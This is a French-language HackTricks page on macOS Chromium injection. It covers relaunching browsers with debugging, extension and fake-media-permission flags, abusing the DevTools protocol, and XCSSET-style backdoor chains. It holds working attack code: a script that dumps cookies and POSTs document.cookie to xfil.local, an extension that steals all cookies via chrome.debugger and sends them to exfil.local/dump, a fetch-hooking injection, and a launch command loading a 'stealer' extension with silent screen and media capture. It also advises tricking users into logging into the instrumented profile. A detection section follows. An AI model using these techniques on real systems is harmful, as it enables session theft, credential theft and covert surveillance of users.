# <span class="translation-source-anchor" id="macos-chromium-injection"></span>Injection Chromium sous macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Informations de base

Les navigateurs basés sur Chromium, comme Google Chrome, Microsoft Edge, Brave, Arc, Vivaldi et Opera, utilisent tous les mêmes options de ligne de commande, fichiers de préférences et interfaces d’automatisation DevTools. Sous macOS, tout utilisateur ayant accès à l’interface graphique peut mettre fin à une session de navigateur existante et la relancer avec des options, des extensions ou des points de terminaison DevTools arbitraires, exécutés avec les droits de la cible.

#### <span class="translation-source-anchor" id="launching-chromium-with-custom-flags-on-macos"></span>Lancer Chromium avec des options personnalisées sous macOS

macOS ne conserve qu’une seule instance d’interface par profil Chromium ; l’instrumentation nécessite donc généralement de forcer la fermeture du navigateur (par exemple avec `osascript -e 'tell application "Google Chrome" to quit'`). Les attaquants le relancent généralement via `open -na "Google Chrome" --args <flags>` afin d’injecter des arguments sans modifier le bundle de l’application. Envelopper cette commande dans un LaunchAgent utilisateur (`~/Library/LaunchAgents/*.plist`) ou un hook de connexion garantit que le navigateur altéré redémarre après un redémarrage ou une fermeture de session.

#### <span class="translation-source-anchor" id="--load-extension-flag"></span>Option `--load-extension`

L’option `--load-extension` charge automatiquement les extensions non empaquetées (chemins séparés par des virgules). Associez-la à `--disable-extensions-except` pour bloquer les extensions légitimes tout en forçant l’exécution de votre seule charge utile. Les extensions malveillantes peuvent demander des autorisations à fort impact telles que `debugger`, `webRequest` et `cookies` pour accéder aux protocoles DevTools, modifier les en-têtes CSP, rétrograder HTTPS ou exfiltrer des données de session dès le démarrage du navigateur.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="--remote-debugging-port----remote-debugging-pipe-flags"></span>Options `--remote-debugging-port` / `--remote-debugging-pipe`

Ces options exposent le protocole Chrome DevTools (CDP) sur TCP ou via un tube, afin que des outils externes puissent piloter le navigateur. Google a constaté une utilisation abusive généralisée de cette interface par des voleurs d’informations et, à partir de Chrome 136 (mars 2025), les options sont ignorées pour le profil par défaut, sauf si le navigateur est lancé avec un `--user-data-dir` non standard. Cela impose le chiffrement lié à l’application (App-Bound Encryption) aux profils réels, mais les attaquants peuvent toujours créer un nouveau profil, contraindre la victime à s’y authentifier (hameçonnage/aide au triage) et récolter les cookies, les jetons, les états de confiance de l’appareil, ou les inscriptions WebAuthn via CDP.<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="--user-data-dir-flag"></span>Option `--user-data-dir`

Cette option redirige l’ensemble du profil du navigateur (historique, cookies, données de connexion, fichiers de préférences, etc.) vers un chemin contrôlé par l’attaquant. Elle est obligatoire pour utiliser les versions récentes de Chrome avec `--remote-debugging-port` et permet également d’isoler le profil altéré afin d’y déposer des fichiers `Preferences` ou `Secure Preferences` préremplis, qui désactivent les alertes de sécurité, installent automatiquement des extensions et modifient les protocoles par défaut.

#### <span class="translation-source-anchor" id="--use-fake-ui-for-media-stream-flag"></span>Option `--use-fake-ui-for-media-stream`

Cette option contourne la demande d’autorisation d’accès à la caméra et au micro, de sorte que toute page appelant `getUserMedia` obtient immédiatement l’accès. Associez-la à des options telles que `--auto-select-desktop-capture-source="Entire Screen"`, `--kiosk` ou aux commandes CDP `Browser.grantPermissions` pour capturer silencieusement l’audio et la vidéo, partager le bureau ou satisfaire aux vérifications d’autorisation WebRTC sans interaction de l’utilisateur.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="delivery--relaunch-patterns-seen-in-the-wild"></span>Schémas de livraison et de relance observés sur le terrain

L’abus de CDP constitue généralement une étape de **post-exploitation** plutôt que la charge utile initiale. Une récente campagne ciblant les développeurs macOS a utilisé une phase de compilation Xcode **`Run Script` corrompue** (`PBXShellScriptBuildPhase`) afin que le code ne s’exécute que lorsque la victime **compilait** le projet, et non lorsqu’elle le clonait ou l’ouvrait simplement. Après cette première exécution, le logiciel malveillant a également infecté d’autres arborescences `.xcodeproj`, ajouté des hooks Git `pre-commit` malveillants et recherché d’autres projets Xcode dans les archives ZIP.<sup>[[3]](#references)</sup>

Pour les abus de Chromium, c’est important, car l’attaquant n’a pas besoin de modifier le binaire du navigateur lui-même. Un installateur temporaire utilisant une phase de compilation et `osascript` peut plutôt installer un **wrapper de navigateur** (LaunchAgent, élément d’ouverture de session, entrée dans le Dock, lanceur d’application piégé, etc.) qui relance le navigateur légitime avec des options contrôlées par l’attaquant chaque fois que l’utilisateur le démarre.<sup>[[3]](#references)</sup>

> [!TIP]
> Sur les postes de développeurs, inspectez les fichiers `.pbxproj`, `.git/hooks/pre-commit` et les ZIP contenant des `.xcodeproj` afin de repérer les commandes `curl`, `osascript`, `xxd` inattendues, les encodages `base64` imbriqués ou la logique de relance de Chrome.

## <span class="translation-source-anchor" id="remote-debugging--devtools-protocol-abuse"></span>Abus du protocole de débogage à distance et de DevTools

Une fois Chrome relancé avec un `--user-data-dir` dédié et un `--remote-debugging-port`, vous pouvez vous connecter via CDP (par exemple avec `chrome-remote-interface`, `puppeteer` ou `playwright`) et automatiser des opérations à privilèges élevés :

- **Vol de cookies et de sessions :** `Network.getAllCookies` et `Storage.getCookies` renvoient les valeurs HttpOnly même lorsque le chiffrement App-Bound bloquerait normalement l’accès au système de fichiers, car CDP demande au navigateur en cours d’exécution de les déchiffrer.
- **Altération des autorisations :** `Browser.grantPermissions` et `Emulation.setGeolocationOverride` permettent de contourner les demandes d’autorisation pour la caméra et le micro (en particulier en combinaison avec `--use-fake-ui-for-media-stream`) ou de falsifier les vérifications de sécurité fondées sur la localisation.
- **Injection de frappes et de scripts :** `Runtime.evaluate` exécute du JavaScript arbitraire dans l’onglet actif, ce qui permet de récupérer des identifiants, de modifier le DOM ou d’injecter des balises de persistance qui survivent à la navigation.<sup>[[1]](#references)</sup>
- **Exfiltration en direct :** `Network.webRequestWillBeSentExtraInfo` et `Fetch.enable` interceptent en temps réel les requêtes et réponses authentifiées sans toucher aux artefacts sur le disque.

```javascript
import CDP from 'chrome-remote-interface';

(async () => {
  const client = await CDP({host: '127.0.0.1', port: 9222});
  const {Network, Runtime} = client;
  await Network.enable();
  const {cookies} = await Network.getAllCookies();
  console.log(cookies.map(c => `${c.domain}:${c.name}`));
  await Runtime.evaluate({expression: "fetch('https://xfil.local', {method:'POST', body:document.cookie})"});
  await client.close();
})();
```

Comme Chrome 136 bloque CDP sur le profil par défaut, copier-coller le répertoire existant de la victime `~/Library/Application Support/Google/Chrome` vers un emplacement de préparation ne permet plus d’obtenir les cookies déchiffrés. À la place, manipulez l’utilisateur pour qu’il s’authentifie dans le profil instrumenté (par exemple lors d’une session d’assistance « utile ») ou interceptez les jetons MFA en transit via des hooks réseau contrôlés par CDP.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="xcsset-style-cdp-backdoor-chain"></span>Chaîne de porte dérobée CDP de type XCSSET

Voici un schéma pratique utilisé par les logiciels malveillants :

1. Redémarrer l’implant ou le wrapper en espace utilisateur à chaque lancement de Chrome.
2. Lancer le navigateur légitime avec `--remote-debugging-port=<port>` et, à partir de Chrome 136, généralement avec un `--user-data-dir=<dir>` non standard associé.
3. Démarrer un utilitaire qui se connecte au WebSocket CDP local et enregistre un hook pré-document avec `Page.addScriptToEvaluateOnNewDocument`.<sup>[[2]](#references)</sup>

Cet utilitaire peut injecter du JavaScript **avant** l’exécution du code du site, ce qui est idéal pour intercepter `window.fetch`, `XMLHttpRequest`, les fournisseurs de portefeuilles ou les processus de remplissage automatique, sans modifier de fichiers sur le disque.<sup>[[3]](#references)</sup>

```javascript
await Page.enable();
await Runtime.enable();
await Page.addScriptToEvaluateOnNewDocument({
  source: `
    const oldFetch = window.fetch;
    window.fetch = async (...args) => {
      console.log('__HT__' + JSON.stringify(args[0]));
      return oldFetch(...args);
    };
  `
});
Runtime.consoleAPICalled(({args}) => { /* helper parses __HT__ */ });
```

Une variante plus sophistiquée transforme le navigateur en **passerelle de commandes vers l’hôte** : le JavaScript injecté émet un `console.log` encadré par un délimiteur, l’utilitaire local surveille `Runtime.consoleAPICalled`, supprime le marqueur, exécute le reste via le shell de l’hôte (par exemple avec `exec.Command` de Go) et renvoie stdout/stderr via le WebSocket de l’attaquant. Cela transforme l’exécution de scripts au niveau de l’onglet en un shell inversé presque sans fichier.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="extension-based-injection-via-debugger-api"></span>Injection par extension via l’API Debugger

L’étude de 2023 « Chrowned by an Extension » a montré qu’une extension malveillante utilisant l’API `chrome.debugger` peut s’attacher à n’importe quel onglet et obtenir les mêmes pouvoirs DevTools que `--remote-debugging-port`.<sup>[[6]](#references)</sup> Cela brise les hypothèses initiales d’isolation (les extensions restent dans leur contexte) et permet :

- Le vol silencieux de cookies et d’identifiants avec `Network.getAllCookies`/`Fetch.getResponseBody`.
- La modification des autorisations des sites (caméra, microphone, géolocalisation) et le contournement des avertissements de sécurité interstitiels, permettant aux pages d’hameçonnage d’imiter les boîtes de dialogue de Chrome.
- La falsification en cours de transmission des avertissements TLS, des téléchargements ou des invites WebAuthn en pilotant par programmation `Page.handleJavaScriptDialog`, `Page.setDownloadBehavior` ou `Security.handleCertificateError`.

Chargez l’extension avec `--load-extension`/`--disable-extensions-except` pour qu’aucune intervention de l’utilisateur ne soit nécessaire. Un script d’arrière-plan minimal qui exploite cette API ressemble à ceci :

```javascript
chrome.tabs.onUpdated.addListener((tabId, info) => {
  if (info.status !== 'complete') return;
  chrome.debugger.attach({tabId}, '1.3', () => {
    chrome.debugger.sendCommand({tabId}, 'Network.enable');
    chrome.debugger.sendCommand({tabId}, 'Network.getAllCookies', {}, (res) => {
      fetch('https://exfil.local/dump', {method: 'POST', body: JSON.stringify(res.cookies)});
    });
  });
});
```

L’extension peut également s’abonner aux événements `Debugger.paused` pour lire les variables JavaScript, modifier les scripts intégrés ou ajouter des points d’arrêt personnalisés qui persistent lors de la navigation. Comme tout s’exécute dans la session graphique de l’utilisateur, Gatekeeper et TCC ne sont pas déclenchés, ce qui rend cette technique idéale pour les logiciels malveillants qui ont déjà été exécutés dans le contexte de l’utilisateur.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="detection--hunting"></span>Détection et recherche de menaces

- Déclenchez une alerte lorsque des navigateurs Chromium sont lancés avec `--remote-debugging-port`, `--remote-debugging-pipe` ou un `--user-data-dir` suspect, en particulier lorsque le processus parent est `bash`, `sh`, `osascript`, `xcodebuild` ou un utilitaire LaunchAgent.
- Recherchez les courtes séquences où un utilitaire ouvre un WebSocket CDP local, enregistre `Page.addScriptToEvaluateOnNewDocument`, puis établit une connexion WebSocket/HTTPS sortante de longue durée.
- Recherchez les passerelles entre la console et le shell en corrélant l’activité du navigateur `Runtime.consoleAPICalled` avec les shells enfants ou les processus auxiliaires qui exécutent des commandes fournies par l’attaquant.
- Sur les Mac de développeurs, examinez les entrées `.pbxproj` `PBXShellScriptBuildPhase`, les hooks Git `pre-commit`, les relanceurs du Dock et des éléments d’ouverture de session, ainsi que les projets Xcode contenus dans des fichiers ZIP, afin de détecter l’installation d’enveloppes de navigateur.

```bash
ps auxww | rg 'Chrome|Brave|Edge.*(--remote-debugging-port|--remote-debugging-pipe|--user-data-dir)'
lsof -nP -iTCP -sTCP:LISTEN | rg 'Chrome|Brave|Edge'
find ~/Library/LaunchAgents /Library/LaunchAgents -name '*.plist' -exec plutil -p {} \; 2>/dev/null | rg 'remote-debugging|Google Chrome|Brave|Edge'
rg -n 'PBXShellScriptBuildPhase|curl|osascript|xxd|base64' ~/Code --glob '*.pbxproj'
```

### <span class="translation-source-anchor" id="tools"></span>Outils

- [https://github.com/breakpointHQ/snoop](https://github.com/breakpointHQ/snoop) - Automatise le lancement de Chromium avec des extensions contenant des charges utiles et expose des hooks CDP interactifs.
- [https://github.com/breakpointHQ/VOODOO](https://github.com/breakpointHQ/VOODOO) - Outil similaire axé sur l’interception du trafic et l’instrumentation du navigateur pour les opérateurs macOS.
- [https://github.com/cyrus-and/chrome-remote-interface](https://github.com/cyrus-and/chrome-remote-interface) - Bibliothèque Node.js permettant d’automatiser les extractions du protocole Chrome DevTools (cookies, DOM, autorisations) lorsqu’une instance `--remote-debugging-port` est active.

### <span class="translation-source-anchor" id="example"></span>Exemple

```bash
# Launch an instrumented Chrome profile listening on CDP and auto-granting media/capture access
osascript -e 'tell application "Google Chrome" to quit'
open -na "Google Chrome" --args \
  --user-data-dir="$TMPDIR/chrome-privesc" \
  --remote-debugging-port=9222 \
  --load-extension="$PWD/stealer" \
  --disable-extensions-except="$PWD/stealer" \
  --use-fake-ui-for-media-stream \
  --auto-select-desktop-capture-source="Entire Screen"

# Intercept traffic
voodoo intercept -b chrome
```

Trouvez d’autres exemples dans les liens vers les outils.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Protocole Chrome DevTools - domaine Runtime](https://chromedevtools.github.io/devtools-protocol/v8/Runtime/)
- [2] [Protocole Chrome DevTools - domaine Page](https://chromedevtools.github.io/devtools-protocol/tot/Page/)
- [3] [Le retour de l’assassin Xcode : plongée dans la dernière version de XCSSET - Unit 42](https://unit42.paloaltonetworks.com/xcsset-v40-malware-analysis/)
- [4] [Ron Masas (@RonMasas) sur X](https://twitter.com/RonMasas/status/1758106347222995007)
- [5] [Modifications des options de débogage à distance pour améliorer la sécurité - Chrome pour les développeurs](https://developer.chrome.com/blog/remote-debugging-port)
- [6] [Pris au piège d’une extension : abus du protocole Chrome DevTools via l’API Debugger (arXiv:2305.11506)](https://arxiv.org/abs/2305.11506)

{{#include ../../../banners/hacktricks-training.md}}
